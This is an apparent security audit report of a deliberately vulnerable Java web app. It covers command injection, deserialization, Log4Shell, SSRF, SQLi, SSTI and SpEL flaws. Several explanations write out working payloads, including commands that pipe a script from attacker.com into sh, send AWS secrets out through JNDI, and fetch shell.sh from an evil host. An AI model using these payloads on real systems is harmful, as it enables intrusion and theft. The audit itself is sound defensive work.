
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry exposed on all network interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: `LocateRegistry.createRegistry(1099)` starts an RMI registry bound to all interfaces (0.0.0.0) with no authentication, no access control, and no TLS. Any host that can reach port 1099 can list, look up, and invoke the exported remote object, and interact with the registry itself. Beyond direct unauthorized method invocation, RMI endpoints (the registry and the DGC layer) deserialize attacker-controlled Java objects from unauthenticated network clients; this is a well-documented remote code execution vector (e.g., ysoserial JRMP/registry attacks) whenever gadget-chain classes are present on the server classpath. Additionally, since the registry applies no per-caller restrictions, an attacker can `rebind` the `"Hello"` entry with a malicious remote reference, silently redirecting legitimate clients to attacker-controlled objects. An attacker on the network can exploit this by simply connecting to port 1099 with any RMI client or serialization payload. Impact: unauthenticated remote access to the service, potential remote code execution if vulnerable gadgets exist on the classpath, and no transport confidentiality/integrity.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` request parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-supplied `filepath` query parameter is concatenated directly into a command string executed by `sh -c`. Because `sh -c` interprets shell metacharacters, an attacker can break out of the `ls -la` argument and execute arbitrary commands, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` or using `|`, `$(...)`, or backticks. This yields unauthenticated remote code execution on the server with the privileges of the application process, and the command output is returned directly in the HTTP response, giving the attacker immediate read-back of results (exfiltration of credentials, source code, etc.).

### [CRITICAL] OS Command Injection via HTTP `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The raw, attacker-controlled `Host` request header is concatenated into a `curl` command executed through `sh -c`. The `Host` header is not validated against a whitelist and can contain arbitrary bytes, so a request such as `GET /codeinject/host` with `Host: hacked by joychou;cat /etc/passwd` (or `Host: x; curl attacker.com/rev.sh | sh`) results in arbitrary command execution. The output of the injected command is streamed back in the HTTP response, giving an unauthenticated attacker direct remote code execution and command output disclosure.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: attacker-controlled Origin reflected with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint blindly copies the attacker-supplied `Origin` request header into the `Access-Control-Allow-Origin` response header and simultaneously enables `Access-Control-Allow-Credentials: true`. An attacker hosts a page that runs `fetch("http://victim-app/cors/vuln/origin", {credentials: "include"})` in the victim's browser; the browser attaches the victim's session cookies, the server whitelists the attacker's origin (`Access-Control-Allow-Origin: http://evil.com`), and the browser allows the attacker's JavaScript to read the full authenticated response. This defeats the Same-Origin Policy for this endpoint, letting any website read the victim's authenticated data (here the user info returned by the handler) cross-origin.

### [LOW] Wildcard Access-Control-Allow-Origin exposes response to any origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: Setting `Access-Control-Allow-Origin: *` permits JavaScript on any website to read this endpoint's response cross-origin. Because the wildcard value cannot be combined with `Access-Control-Allow-Credentials`, cookies are not attached, so only unauthenticated data is exposed — impact is limited (and the current response is static), but this is an insecure configuration that would leak sensitive or user-specific data if the handler's response ever became authenticated or dynamic.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
in.close();
```
- **Explanation**: The value of the `rememberMe` cookie is fully attacker-controlled and is Base64-decoded and passed directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker can craft a serialized payload with a gadget chain available on the classpath (e.g., ysoserial `CommonsCollections5`, as the code's own comment demonstrates) to achieve unauthenticated remote code execution on the server by simply sending the payload in the cookie to `/deserialize/rememberMe/vuln`.

### [CRITICAL] Jackson `enableDefaultTyping` polymorphic deserialization RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90-93`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The raw user-supplied `payload` request parameter is deserialized by Jackson with `enableDefaultTyping()` enabled, which allows the JSON to specify arbitrary classes to instantiate (`["com.sun.rowset.JdbcRowSetImpl", {"dataSourceName":"ldap://attacker/obj"}]` style gadgets). Any gadget class on the classpath (e.g., JNDI injection via `JdbcRowSetImpl` or `JndiRealmFactory`, as hinted by the commented payload on line 87) results in remote code execution when the attacker posts a crafted JSON payload to `/deserialize/jackson`.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-184
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "hardened" endpoint still deserializes untrusted, attacker-controlled cookie data, relying only on a blacklist of known-bad classes in `AntObjectInputStream`. Blacklist filters for deserialization are an incomplete mitigation: any gadget class not present in the list (new or less-known gadget chains, e.g., other JNDI/templating/fileupload gadgets) can be used to bypass the filter and achieve code execution, so untrusted data is still deserialized at `/deserialize/rememberMe/security`.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of attacker-controlled input (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
```
- **Explanation**: The endpoint `POST /fastjson/deserialize` passes the raw, unauthenticated request body directly to `JSON.parseObject(params)` without any `@type` restriction, safe-mode feature, or allow-list. With the fastjson version bundled in this project (≤ 1.2.24, where autotype is enabled by default), an attacker can submit a JSON payload containing a `@type` key, causing fastjson to instantiate an arbitrary class from the classpath and invoke its setters/getters. Classic gadgets apply, e.g. `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com/Exploit","autoCommit":true}` triggers a JNDI lookup to an attacker-controlled LDAP/RMI server, resulting in remote code execution with the privileges of the application server. The `TemplatesImpl` gadget in the `main` method of this very file demonstrates the intended exploit chain. Impact: full server compromise (RCE). Note that even on newer fastjson versions with autotype disabled by default, this pattern remains exploitable via known cache-bypass gadgets (e.g., the `java.lang.Class` bypass affecting versions up to 1.2.47).

### [LOW] Raw exception message disclosed to the client
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            return e.toString();
        }
```
- **Explanation**: Any exception raised while parsing attacker-supplied JSON is returned verbatim in the HTTP response. Since the exception text includes internal class names (e.g., fastjson autotype check messages, gadget class names) and internal state, this gives an attacker a direct oracle to fingerprint the fastjson version, confirm which gadget classes are rejected/accepted, and fine-tune deserialization exploits against the CRITICAL issue above.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary file write via path traversal in file upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The endpoint `/file/upload` writes the uploaded bytes to `/tmp/` + the client-supplied `originalFilename` with no sanitization or basename check. The multipart filename is fully attacker-controlled, so a crafted request with `filename="../../opt/app/webapps/ROOT/shell.jsp"` escapes `/tmp` and writes arbitrary content to any path the application user can access. Combined with the fact that this endpoint accepts *any* file type (no extension, MIME, or content validation at all), an attacker can plant a webshell in the webroot, overwrite configuration files, JARs, cron scripts, or SSH keys, resulting in remote code execution. The same unchecked filename is reflected in the success message at line 66.

### [HIGH] Path traversal in "picture" upload allows arbitrary file write and file deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although the extension whitelist (lines 97–109), MIME blacklist, and `ImageIO` content check validate the *file content*, the *destination path* is still built from the raw client-controlled `originalFilename`. An attacker can upload a genuine image (passing all three checks) with a filename such as `../../../var/www/html/evil.jpg` to write it outside `/tmp`, overwriting attacker-chosen files whose names end in an image suffix (e.g., served static assets, enabling stored XSS via crafted image content served with a trusted path). Additionally, the rejection/cleanup paths call `deleteFile(filePath)` (lines 107, 125, 136, 148) with the same traversal-controlled path — e.g., a request with `filename="../../etc/important.conf"` reaches line 107 and deletes an arbitrary file on the filesystem before any content validation, giving a denial-of-service/tampering primitive. The fix is to normalize and reduce `getOriginalFilename()` to a basename (or generate a random server-side name) before use.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT accepted without signature verification (token forgery)
- **File**: `src/main/java/org/joychou/controller/Jwt.java`:60
- **CWE**: CWE-347
- **Evidence**:
```
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The fully attacker-controlled `USER_COOKIE` value is handed to `JwtUtils.getNicknameByJavaJwt()`, which decodes the token with java-jwt's `JWT.decode()`. Decoding only base64-parses the token — it never validates the HMAC signature or the algorithm (no `JWT.require(Algorithm.HMAC256(KEY)).build().verify(token)` is ever called). An attacker can therefore forge an arbitrary token, e.g. header `{"alg":"none"}` or signed with any self-chosen key, with payload `{"nickname":"admin_nick"}`, set it as their `USER_COOKIE`, and the server accepts and trusts the forged claims. Since the JWT carries the user identity, any authorization or identity decision based on this token is bypassed — equivalent to impersonating arbitrary users without knowing the signing secret.

### [LOW] JWT session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java`:40
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is a bearer credential valid for 24 hours, but the cookie is only marked `Secure` — `cookie.setHttpOnly(true)` is never called. Any client-side script (e.g., via a single XSS bug elsewhere in the application) can read `document.cookie`, exfiltrate the token, and replay it to impersonate the victim for up to a day. Adding the `HttpOnly` flag would block script-based theft of this credential.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI lookup injection leading to remote code execution (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: Unauthenticated, attacker-controlled request data (`token` from `/log4j?token=...`) is passed directly as the log message to a Log4j 2 logger (`org.apache.logging.log4j.LogManager`). On vulnerable log4j-core versions (2.0-beta9 through 2.14.1, as confirmed by the in-code comment "Fix: Update log4j to lastet version"), Log4j performs message lookups, so an attacker can supply `token=${jndi:ldap://attacker.com/exploit}`. The `${jndi:...}` expression is resolved at logging time, forcing the server to initiate an outbound LDAP/RMI connection to the attacker-controlled endpoint. The attacker's LDAP server can return a reference to a malicious class that the JVM loads and instantiates, yielding arbitrary remote code execution with the privileges of the application (on JDKs where `com.sun.jndi.ldap.object.trustURLCodebase` is enabled or via deserialization/gadget bypasses). Even where direct classloading is blocked, the same injection enables SSRF, exfiltration of secrets/environment variables via nested lookups (e.g., `${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.attacker.com}`), and denial of service. The endpoint requires no authentication and the input is fully attacker-controlled, making exploitation trivial. Remediation: upgrade log4j-core to ≥ 2.17.1 (or ≥ 2.15 for the base CVE), and never pass unsanitized user input directly to logging statements.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Arbitrary File Read via Path Traversal in `/path_traversal/vul`
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'))
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed, completely unsanitized, into `new File(imgFile)` and `Files.readAllBytes(Paths.get(imgFile))` in `getImgBase64()`. There is no validation, canonicalization, or restriction to a base directory, so an attacker can supply relative traversal sequences (e.g., `?filepath=../../../../../etc/passwd`, as documented in the code comment) or absolute paths (e.g., `/etc/shadow`, `C:\Windows\win.ini`) to read any file readable by the application process. The file contents are returned to the attacker Base64-encoded, giving a full arbitrary file read: this exposes configuration files, hardcoded credentials, private keys, and application source code, and can be escalated to remote code execution if secrets (e.g., DB credentials, cloud keys) are harvested. The `/path_traversal/sec` endpoint applies `SecurityUtil.pathFilter`, but the vulnerable `/vul` endpoint is exposed with no authentication shown.

## src/main/java/org/joychou/controller/QLExpress.java



## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly and unvalidated to `Runtime.getRuntime().exec()`. Any unauthenticated attacker can execute arbitrary operating-system commands on the server, e.g. `GET /rce/runtime/exec?cmd=id` or `?cmd=cat%20/etc/passwd`, resulting in full server compromise.

### [CRITICAL] OS Command Injection via `ProcessBuilder` with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is executed through `/bin/sh -c`, so shell metacharacters are interpreted. An unauthenticated attacker can send `GET /rce/ProcessBuilder?cmd=whoami` or inject chained commands (`?cmd=id;cat /etc/shadow` or reverse shells), achieving arbitrary remote code execution.

### [CRITICAL] Remote Code Execution via user-controlled script loading in Nashorn JS engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` request parameter is interpolated into a `load("<url>")` expression evaluated by the Nashorn script engine. An attacker hosting a malicious JavaScript file (e.g. `var x=java.lang.Runtime.getRuntime().exec("...")`) can have the server fetch and execute it with unrestricted access to Java classes, giving unauthenticated remote code execution. The attacker-controlled URL additionally makes the server perform outbound requests (SSRF).

### [CRITICAL] Unsafe deserialization of untrusted YAML allowing arbitrary code execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows instantiation of arbitrary classes through YAML tags. An attacker sends a payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` to `GET /rce/vuln/yarm?content=...`, causing the server to load and run attacker-supplied bytecode — unauthenticated remote code execution.

### [CRITICAL] Arbitrary code execution via `GroovyShell.evaluate` on user input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The raw `content` request parameter is compiled and executed as a Groovy script. An unauthenticated attacker can send `GET /rce/groovy?content="id".execute()` (or any arbitrary Groovy/Java code) to execute commands with the privileges of the application, resulting in full server compromise.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string and executed with `Statement.executeQuery()` on the unauthenticated endpoint `GET /sqli/jdbc/vuln`. An attacker can send e.g. `?username=' OR '1'='1` to return all user rows (the endpoint returns usernames and passwords in the HTTP response), or use `UNION SELECT`/stacked techniques to exfiltrate arbitrary table contents from the database. Depending on DB user privileges, data modification via stacked queries may also be possible.

### [HIGH] SQL Injection despite use of PreparedStatement (concatenated query)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: `PreparedStatement` only provides parameterization when values are bound via `?` placeholders. Here the attacker-controlled `username` parameter is concatenated into the SQL text before it is passed to `prepareStatement()`, so the payload is parsed as SQL. On the unauthenticated endpoint `GET /sqli/jdbc/ps/vuln`, a request such as `?username=joychou' or 'a'='a` bypasses the WHERE clause and the resulting rows (including password fields) are returned in the response, enabling full data exfiltration.

### [HIGH] MyBatis SQL Injection (`${}` interpolation) in findByUserNameVuln01
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` request parameter is passed unvalidated to the MyBatis mapper `findByUserNameVuln01`, which interpolates it into the query (as documented in the endpoint's own comment: `select * from users where username = 'joychou' or '1'='1'`), i.e. the mapper uses `${}` instead of `#{}`. On the unauthenticated endpoint `GET /sqli/mybatis/vuln01`, an attacker supplies `?username=' or '1'='1` to dump all user records (including password columns, since `User` objects are serialized directly into the response), and can craft `UNION`-based payloads to read arbitrary database data.

### [HIGH] MyBatis SQL Injection in LIKE clause (findByUserNameVuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The `username` parameter reaches the MyBatis mapper `findByUserNameVuln02` unsanitized, where it is interpolated into a LIKE clause (documented as `select * from users where username like '%joychou' or '1'='1%'`), meaning `${}` string interpolation is used rather than bound parameters. On the unauthenticated endpoint `GET /sqli/mybatis/vuln02`, an attacker breaks out of the LIKE string with e.g. `?username=%' or '1'='1` to make the WHERE clause always true, retrieving every user row including password hashes, and can escalate to UNION-based extraction of other tables.

### [HIGH] ORDER BY SQL Injection (findByUserNameVuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into the ORDER BY clause of the query (documented as `select * from users order by id desc-- asc`), where bind parameters cannot be used for column names — making `${}` interpolation injectable. On the unauthenticated endpoint `GET /sqli/mybatis/orderby/vuln03`, an attacker can inject arbitrary SQL after `ORDER BY`, e.g. `?sort=(CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a' THEN id ELSE username END)` for blind boolean-based extraction of the users table, or use `INTO OUTFILE`/error-based techniques depending on MySQL configuration to escalate to arbitrary data disclosure.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF with arbitrary protocol support (file://) leading to local file read
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The unauthenticated, user-controlled `url` parameter is passed directly to `HttpUtils.URLConnection()`, which (per the class documentation) supports `file`, `ftp`, `http`, `https`, `jar`, and `netdoc` protocols and returns the response body to the caller. An attacker can request `?url=file:///etc/passwd` to read arbitrary local files, or `?url=http://169.254.169.254/latest/meta-data/` to steal cloud instance credentials and probe/interact with internal-only services. The response is reflected back, making this a full-read SSRF.

### [CRITICAL] SSRF / arbitrary file read via URL.openStream with response streamed back
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
        URL u = new URL(url);
        int length;
        byte[] bytes = new byte[1024];
        inputStream = u.openStream(); // send request
        outputStream = response.getOutputStream();
        while ((length = inputStream.read(bytes)) > 0) {
            outputStream.write(bytes, 0, length);
        }
```
- **Explanation**: No validation of any kind is applied to `url` before `new URL(url).openStream()`. Since `URL.openStream()` supports the `file:` protocol (as the endpoint's own documentation demonstrates with `file:///etc/passwd`), an unauthenticated attacker can read arbitrary files on the server, with the file contents streamed directly into the HTTP response. Internal HTTP endpoints are equally reachable (`http://127.0.0.1:8080/...`, cloud metadata), yielding full-read SSRF.

### [HIGH] SSRF via HttpURLConnection without any URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-supplied `url` is fetched server-side with no scheme, host, or IP allowlist/denylist, and redirects are followed by default. An unauthenticated attacker can force the server to send GET requests to internal hosts (e.g., `http://127.0.0.1:8080/actuator`, internal admin APIs, `169.254.169.254`), with the response body returned to the attacker.

### [HIGH] SSRF via HttpAsyncClients without any URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The raw `url` request parameter is passed to the Apache HttpAsyncClient sink with no validation; redirects are followed by default. An unauthenticated attacker can pivot through the application to access internal network services and cloud metadata endpoints, receiving the response body back.

### [HIGH] SSRF via Hutool HttpUtil.get without any URL validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The user-controlled `url` is fetched with `HttpUtil.get(url)` with no scheme/host/IP checks. An unauthenticated attacker can scan the internal network, hit internal-only HTTP services, and read the responses (full-read SSRF), e.g. `?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/`.

### [HIGH] SSRF via RestTemplate with redirect following and no host validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The user-controlled `url` is passed to `httpService.RequestHttp()`, which performs the request with no IP/scheme allowlist and follows redirects. An unauthenticated attacker can reach internal services directly, or host an external redirector to bypass any naive scheme checks, with the response reflected back to them.

### [HIGH] DNS rebinding bypasses the SSRF check (check-then-use TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The SSRF check resolves the hostname and validates the resolved IPs, but `HttpUtil.get(url)` then resolves the same hostname a second time when the actual request is made. An attacker controlling a DNS name with a very low TTL (the code itself disables DNS caching to make re-resolution reliable) can alternate A records between a benign public IP (which passes `checkSSRFWithoutRedirect`) and an internal IP such as `169.254.169.254` or `127.0.0.1`, which is used by the second resolution. This TOCTOU completely bypasses the validation, granting full SSRF against the internal network to an unauthenticated attacker.

### [MEDIUM] SSRF via RestTemplate without host/IP allowlist (redirect ban is the only control)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: Although redirects are disabled, there is no validation of the destination host, IP, or scheme. An unauthenticated attacker can still directly request internal addresses (e.g., `?url=http://169.254.169.254/latest/meta-data/` or `http://internal-service:8080/`) and read the responses. Banning redirects only removes one exploitation technique, not the SSRF itself.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity template evaluation
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();
        ...
        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is bound directly from user input (no authentication or validation) and passed to `Velocity.evaluate()`, which parses and executes it as a Velocity template. An attacker can inject Velocity directives that abuse Java reflection to execute arbitrary commands, e.g.:

  `GET /ssti/velocity?template=%23set($e%3D%22e%22)%3B$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22%2Cnull).invoke(null%2Cnull).exec(%22open%20-a%20Calculator%22)`

  This yields unauthenticated remote code execution on the server (arbitrary command execution, full system compromise). The fix, as noted in the code's own comment, is to avoid evaluating user-controlled content with `Velocity.evaluate()`; treat user input as data (e.g., render it via a context variable) rather than as template source, or use a sandboxed configuration such as SecureUberspector with restricted method access.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution in `/spel/vuln1`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The raw, attacker-controlled request parameter `value` is passed directly to `SpelExpressionParser.parseExpression()`. Because no evaluation context is supplied, SpEL defaults to a full-privilege `StandardEvaluationContext`, which permits type references (`T(...)`), constructor invocation, and arbitrary method calls. An unauthenticated attacker can send `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("curl http://evil/shell.sh -o /tmp/s")` (or `new java.lang.ProcessBuilder(...)` chained with `.start()`) to execute arbitrary operating-system commands on the server, resulting in complete remote code execution and server compromise.

### [CRITICAL] SpEL Injection leading to Remote Code Execution in `/spel/vuln2`
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
